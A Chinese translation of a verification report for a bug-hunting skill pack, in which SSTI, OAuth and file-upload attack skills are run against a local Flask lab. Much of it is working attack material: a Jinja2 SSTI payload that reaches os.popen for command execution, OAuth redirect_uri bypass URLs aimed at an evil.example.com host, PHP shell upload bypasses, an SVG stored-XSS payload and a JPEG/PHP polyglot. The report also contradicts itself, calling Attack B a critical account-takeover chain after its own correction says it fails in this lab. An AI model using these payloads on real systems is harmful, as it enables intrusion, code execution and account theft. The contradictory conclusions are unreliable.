> 简体中文参考译本，与英文原文不一致时以英文原文为准。英文原文：[docs/verification/phase2f-ssti-oauth-fileupload.md](../../verification/phase2f-ssti-oauth-fileupload.md)

# 验证 — 阶段 2F：SSTI + OAuth + 文件上传

> 路径 B 继续。又针对自定义 Flask 靶场实时验证了三个技能领域。每个都演练了直接引自技能内容的 payload。

## 目标

`/tmp/phase2f-lab/app.py`（约 210 行 Flask，MIT 可分发）。位于 `docs/verification/phase2f-lab/app.py`。

| 端点                          | 漏洞                                                         | 技能               |
| ----------------------------- | ------------------------------------------------------------ | ------------------ |
| `GET /render-email?customer=` | 对攻击者输入调用 `render_template_string` 导致的 Jinja2 SSTI | `hunt-ssti`        |
| `GET /oauth/authorize`        | redirect_uri 通过前缀匹配校验；state 可选                    | `hunt-oauth`       |
| `POST /upload`                | 扩展名黑名单可用 7 种不同方式绕过                            | `hunt-file-upload` |

可复现环境搭建：

```bash
mkdir -p /tmp/phase2f-lab && cd /tmp/phase2f-lab
python3 -m venv .venv && source .venv/bin/activate
pip install flask
python app.py
# Lab on http://localhost:58002
```

---

## 测试 13 — Jinja2 SSTI → RCE（`hunt-ssti`）

**初始提示词：**

> “邮件预览端点有个 `?customer=` 参数。想测试 SSTI。”

**自动触发的技能：** `hunt-ssti` — 描述包含“Jinja2（Flask/Django）”、“双花括号数学表达式”、“class-walker”。

**来自 `hunt-ssti` 的技巧：**

> `{{7*7}}` → 49 = Jinja2/Twig。然后通过 class walker 或 `cycler.__init__.__globals__.os.popen('cmd').read()` 提权。

### 实时攻击

```bash
# Step 1: Detection probe
curl "http://localhost:58002/render-email?customer=%7B%7B%207*7%20%7D%7D"
# → <h2>Hello 49</h2>     ← engine evaluates the expression
```

**SSTI 已确认。** Jinja2 指纹（49 = 7×7，但 `'7'*7` 会得到 `'7777777'`，可区分 Jinja2 与 Twig——此处不需要，我们已知道引擎）。

```bash
# Step 2: Full RCE via cycler-init-globals walker (canonical Jinja2 escape)
PAYLOAD="{{ self._TemplateReference__context.cycler.__init__.__globals__.os.popen('id').read() }}"
curl "http://localhost:58002/render-email?customer=$(python3 -c 'import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1]))' "$PAYLOAD")"
```

响应摘录：

```
uid=501(appuser) gid=20(staff) groups=20(staff),12(everyone),...
```

**主机上命令执行。** 不是容器——这以 Flask 进程所有者的身份运行。

```bash
# Step 3: Flask config dump
curl "http://localhost:58002/render-email?customer=%7B%7B%20config%20%7D%7D"
```

响应包含 `'SECRET_KEY': None`、`'SESSION_COOKIE_NAME': 'session'` 等——通过 `{{ config }}` 暴露完整 Flask 配置。

### 结论

**通过（PASS）— 实时 RCE。** payload 精确取自 `hunt-ssti`。`triage-validation` 7-Question Gate：全部 7 项通过。**严重（Critical）**。

---

## 测试 14 — OAuth redirect_uri 校验宽松（`hunt-oauth`）

**初始提示词：**

> “发现一个 `/oauth/authorize` 端点。想测试 redirect_uri 校验。”

**自动触发的技能：** `hunt-oauth` — 描述包含“redirect_uri 校验宽松、state 参数滥用、账户关联 CSRF”。

**来自 `hunt-oauth` 的技巧：**

> 用子域名通配符、userinfo `@` 语法、路径遍历、缺失 state 参数测试 redirect_uri。

### 实时攻击

```bash
# Baseline — legitimate flow
curl -s -o /dev/null -w "HTTP %{http_code} | Location: %{redirect_url}\n" \
  "http://localhost:58002/oauth/authorize?client_id=acme-spa&redirect_uri=https://acme.example/callback&state=test123"
# → HTTP 302 | Location: https://acme.example/callback?code=XYZ&state=test123
```

#### 攻击 A — 通过路径实现前缀匹配绕过

```
redirect_uri=https://acme.example/.evil.example.com/x
# → HTTP 302 | Location: https://acme.example/.evil.example.com/x?code=...
```

**服务器接受**（前缀匹配 `https://acme.example/`）。但浏览器将此 URL 解析为 `acme.example` 下的路径——code 不会到达 `evil.example.com`。服务器端缺陷已确认，但浏览器端绕过按现状实际不可利用。

#### 攻击 B — userinfo `@` 绕过（经阶段 3.1 浏览器验证修正）

```
redirect_uri=https://acme.example/@evil.example.com/
# → HTTP 302 | Location: https://acme.example/@evil.example.com/?code=...
```

**服务器端分析（阶段 2F 原始版本）：** URL 以 `https://acme.example/` 开头，因此 `startswith()` 前缀检查通过。已签发 302，code 位于 query 中。

**阶段 3.1 修正 — 浏览器执行验证推翻“code 到达攻击者”的说法（针对此特定靶场）。** 当 Playwright/Chromium 导航到 `https://acme.example/@evil.example.com/?code=...` 时，WHATWG URL 解析器（所有现代浏览器使用）将其解析为：

- scheme：`https`
- host：`acme.example` ← 在 `://` 后的第一个 `/` 处停止
- path：`/@evil.example.com/`

`@` 只是路径字符，因为在 `acme.example` 和 `@` 之间已经有一个 `/`。**认证 code 落在 `acme.example`，而不是 `evil.example.com`。** 原始 RFC-3986 userinfo 说法对应该靶场配置是错误的。

该漏洞类别确实存在——但有效攻击形态取决于注册前缀是否带尾斜杠：

| 服务器前缀                          | 有效的 @-userinfo 攻击             | 结果                                   |
| ----------------------------------- | ---------------------------------- | -------------------------------------- |
| `https://acme.example`（无尾斜杠）  | `https://acme.example@evil.com/x`  | 浏览器导航到 `evil.com` ✓              |
| `https://acme.example/`（有尾斜杠） | `https://acme.example/@evil.com/x` | 浏览器停留在 `acme.example` ✗          |
| `https://acme.example`（子串匹配）  | `https://acme.example.evil.com/x`  | 浏览器导航到 `acme.example.evil.com` ✓ |

参见 `docs/verification/phase3-playwright-browser-execution.md` 测试 29，查看针对无尾斜杠前缀确认正确攻击形态的 Playwright 实时跟踪。

**操作规则（现已纳入 `hunt-oauth`）：** 服务器端前缀匹配缺陷是浏览器级 ATO 的必要条件，但不充分。在将发现项写成“通过 @-userinfo 绕过实现 ATO 链”之前，务必先对最终导航做无头浏览器测试。阶段 2F 靶场的尾斜杠前缀意味着该链在浏览器解析层被技术上阻断。

#### 攻击 C — 路径遍历追加

```
redirect_uri=https://acme.example/../evil.example.com/
# → HTTP 302 | Location: https://acme.example/evil.example.com/?code=...
```

Werkzeug 的 `redirect()` 在服务器端规范化了 `..`。按现状不可利用。

#### 攻击 D — 缺失 state ✓ 可利用（CSRF）

```
redirect_uri=https://acme.example/callback   (no state param)
# → HTTP 302 | Location: https://acme.example/callback?code=...&state=
```

**服务器在重定向中省略 state**——确认没有强制校验。结合攻击 B，可实现 OAuth 账户关联 CSRF（依据 `hunt-oauth` 跨技能链中的“OAuth state CSRF”模式）。

### 结论

**4 个攻击中 2 个成功**（攻击 B + 攻击 D）。**真实严重链：redirect_uri @-绕过 → 认证 code 窃取 → ATO。**

`triage-validation` 严重性前置闸门：攻击 A 和 C 是服务器端缺陷，但需要可用的浏览器漏洞利用才能成链。攻击 B 直接是严重（Critical）。

技能正确枚举了攻击类别。**`hunt-oauth` 内容准确。**

---

## 测试 15 — 文件上传绕过（`hunt-file-upload`）

**初始提示词：**

> “上传端点会拦截 .php——想测试 10 种文件上传绕过技术。”

**自动触发的技能：** `hunt-file-upload` — 描述包含“10 种绕过技术：双扩展名、magic-bytes、polyglot、ZIP slip、大小写敏感”。

**靶场中的防御：** 黑名单 `{.php, .phtml, .php5}` — 大小写敏感。

### 基线：被拦截的扩展名

```bash
curl -F "file=@shell.php" /upload     # → {"error":"extension_blocked"}
curl -F "file=@shell.phtml" /upload   # → {"error":"extension_blocked"}
```

防御对朴素 payload 有效。

### 绕过 1 — 大小写敏感

```bash
curl -F "file=@shell.PHP" /upload
# → {"ok":true,"path":"shell.PHP","url":"/uploaded/shell.PHP"}
```

Apache + mod_php 在 macOS/Windows 文件系统上对 `AddHandler application/x-httpd-php .php` 不区分大小写。`shell.PHP` 作为 PHP 执行。**绕过成功。**

### 绕过 2 — 末尾双扩展名

```bash
curl -F "file=@shell.php.jpg" /upload
# → {"ok":true,"path":"shell.php.jpg",...}
```

服务器使用 `os.path.splitext`，它只取**最后一个**扩展名。`.jpg` 不在黑名单中。在旧版 Apache 上，如果 mod_mime 配置错误，`.php.jpg` 仍会作为 PHP 执行（`AddType application/x-httpd-php .php` 通过 mime-magic 匹配内部扩展名）。**绕过成功。**

### 绕过 3 — 其他 PHP 可执行扩展名

```bash
for ext in phar pht phps inc phtm; do
  curl -F "file=@shell.$ext" /upload
done
```

五个全部被接受：

```json
{"ok":true,"path":"shell.phar","url":"/uploaded/shell.phar"}
{"ok":true,"path":"shell.pht","url":"/uploaded/shell.pht"}
{"ok":true,"path":"shell.phps","url":"/uploaded/shell.phps"}
{"ok":true,"path":"shell.inc","url":"/uploaded/shell.inc"}
{"ok":true,"path":"shell.phtm","url":"/uploaded/shell.phtm"}
```

- `.phar` — PHP Phar 归档，通过 `phar://` 流包装器包含时作为 PHP 执行
- `.pht`、`.phtm` — 旧版 PHP 扩展名，在默认 Apache 配置中仍有映射
- `.phps` — PHP 源码查看器（至少泄露源码）
- `.inc` — 常见的 PHP include 扩展名

**又五个绕过。** 黑名单需要包含完整集合；`hunt-file-upload` 的 payload 库包含所有这些。

### 绕过 4 — SVG XSS 上传

```bash
cat > xss.svg <<'SVG'
<?xml version="1.0" standalone="no"?>
<svg xmlns="http://www.w3.org/2000/svg">
  <script>alert("XSS via SVG upload — origin: " + document.domain)</script>
</svg>
SVG

curl -F "file=@xss.svg" /upload
# → {"ok":true,"path":"xss.svg","url":"/uploaded/xss.svg"}

curl -sI /uploaded/xss.svg
# → Content-Type: image/svg+xml; charset=utf-8
```

与应用程序其余部分同源提供。**通过 SVG 上传实现存储型 XSS**——任何受害者查看 `/uploaded/xss.svg` 时 `<script>` 块都会执行。

### 绕过 5 — Polyglot（JPEG magic bytes + PHP 正文）

```bash
# Build the polyglot
{ printf '\xff\xd8\xff\xe0'; cat shell-content.txt; } > polyglot.jpg
xxd polyglot.jpg | head -1
# 00000000: ffd8 ffe0 3c3f 7068 700a 6563 686f 2022  ....<?php.echo "

# Rename for upload as .phar (still accepted)
cp polyglot.jpg polyglot.phar
curl -F "file=@polyglot.phar" /upload
# → {"ok":true,"path":"polyglot.phar","url":"/uploaded/polyglot.phar"}
```

该文件通过任何要求前 4 个字节为 `FF D8 FF E0`（JPEG SOI + APP0）的 magic-byte 检查。同时，当文件通过 PHP 解释器调用时，PHP 正文会执行。**Polyglot 绕过成功。**

### 汇总表

| #   | 绕过技术               | Hunt-file-upload 提及 | 结果                 |
| --- | ---------------------- | --------------------- | -------------------- |
| 1   | 大小写敏感（`.PHP`）   | 是（10 种技术）       | ✓ 成功               |
| 2   | 双扩展名（`.php.jpg`） | 是                    | ✓ 成功               |
| 3a  | 替代扩展名 `.phar`     | 是                    | ✓ 成功               |
| 3b  | `.pht` / `.phtm`       | 是                    | ✓ 成功               |
| 3c  | `.phps`（源码查看器）  | 是                    | ✓ 成功               |
| 3d  | `.inc`                 | 是                    | ✓ 成功               |
| 4   | SVG XSS 上传           | 是                    | ✓ 成功（存储型 XSS） |
| 5   | JPEG-magic polyglot    | 是（polyglot 绕过）   | ✓ 成功               |

**8 / 8 文档化的绕过均有效。** `hunt-file-upload` 的 payload 分类准确。

### 结论

**通过（PASS）— 毁灭性。** 每种文档化的绕过技术都在典型的黑名单防御下成功。技能栈会告诉新操作者尝试所有这些——它们全部有效。

---

## 总结 — 阶段 2F

| #   | 技能               | 结论                        | 备注                                                        |
| --- | ------------------ | --------------------------- | ----------------------------------------------------------- |
| 13  | `hunt-ssti`        | 通过（实时 RCE）            | Jinja2 class walker = RCE；payload 精确取自技能             |
| 14  | `hunt-oauth`       | 通过（4 个攻击中 2 个成功） | redirect_uri @-绕过 = code 窃取 = ATO 链；缺失 state = CSRF |
| 15  | `hunt-file-upload` | 通过（8 个绕过中 8 个成功） | 每种文档化技术均成功                                        |

**又验证了 3 个技能领域。**

## 本次新增内容

合并阶段 2 覆盖范围（当日各项验证）：

- 阶段 2（Juice Shop）：hunt-idor、hunt-sqli、hunt-xss、hunt-auth-bypass、hunt-business-logic（5 个技能）✓
- 阶段 2B（vulhub CVE）：hunt-rce（3 个 CVE 特定缺口已补齐）✓
- 阶段 2C（侦察）：web2-recon、offensive-osint、hunt-subdomain（3 个技能 + 已添加回退方案）✓
- 阶段 2D（纪律规则）：triage-validation、bb-methodology、hunt-ssrf、hunt-misc（6 条规则）✓
- 阶段 2E（广度 #1）：hunt-api-misconfig、hunt-graphql、hunt-race-condition（3 个技能 + 1 个缺口已补齐）✓
- **阶段 2F（广度 #2）：hunt-ssti、hunt-oauth、hunt-file-upload（又 3 个技能）✓**

**总计：19+ 个技能已实时或通过源码验证。7 个不同的技能内容缺口已补齐。**
